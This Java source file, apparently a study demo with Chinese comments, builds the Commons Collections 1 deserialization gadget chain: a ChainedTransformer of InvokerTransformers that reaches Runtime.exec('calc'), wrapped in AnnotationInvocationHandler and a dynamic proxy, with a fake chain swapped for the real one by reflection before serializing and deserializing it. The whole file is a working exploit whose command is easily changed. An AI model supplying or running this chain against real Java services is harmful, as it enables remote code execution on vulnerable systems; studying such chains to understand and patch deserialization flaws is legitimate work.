package com.nk7.cc.demo;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.map.LazyMap;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;

import java.io.*;
import java.util.HashMap;
import java.util.Map;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.Proxy;
import java.lang.reflect.Field;
import java.io.FileInputStream;
import java.io.FileOutputStream;
/**
 * 调试版：展示 LazyMap 在“自动流程”中触发 Transformer 的机制。
 * readObject 里访问 map.get()，用于模拟反序列化时的自动触发点。
 */
public class LazyMapTriggerTraceDemo {
    public static void main(String[] args) throws Exception {
        Map inner = new HashMap();
        // 先用假链，防止构造时提前触发
        Transformer[] fakeTransformers = new Transformer[]{
                new ConstantTransformer(1)
        };

        Transformer[] realTransformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String.class},
                        new Object[]{"calc"}  // Mac 改成 "open -a Calculator"
                ),
                new ConstantTransformer(1)
        };

        ChainedTransformer transformerChain = new ChainedTransformer(fakeTransformers);
        // 构造 LazyMap，注意 key 必须是 "value"（Target 注解的方法名）
        inner.put("value", "xxx");
        Map outerMap = LazyMap.decorate(inner, transformerChain);

        // 反射获取 AnnotationInvocationHandler 构造方法
        Class cls = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor constructor = cls.getDeclaredConstructor(Class.class, Map.class);
        constructor.setAccessible(true);

        // 创建 handler（用 LazyMap）
        InvocationHandler handler = (InvocationHandler) constructor.newInstance(Target.class, outerMap);

        // 创建动态代理 Map
        Map proxyMap = (Map) Proxy.newProxyInstance(
                Map.class.getClassLoader(),
                new Class[]{Map.class},
                handler
        );

        // 用 AnnotationInvocationHandler 包装代理 Map
        Object obj = constructor.newInstance(Target.class, proxyMap);

        // 替换成真正的攻击链
        setFieldValue(transformerChain, "iTransformers", realTransformers);

        // 序列化 + 反序列化
        serialize(obj, "cc1.ser");
        unserialize("cc1.ser");
    }

    public static void serialize(Object obj, String fileName) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream(fileName));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String fileName) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(fileName));
        Object obj = ois.readObject();
        ois.close();
        return obj;
    }

    private static void setFieldValue(Object obj, String fieldName, Object value) throws Exception {
        Field field = obj.getClass().getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(obj, value);
    }

}
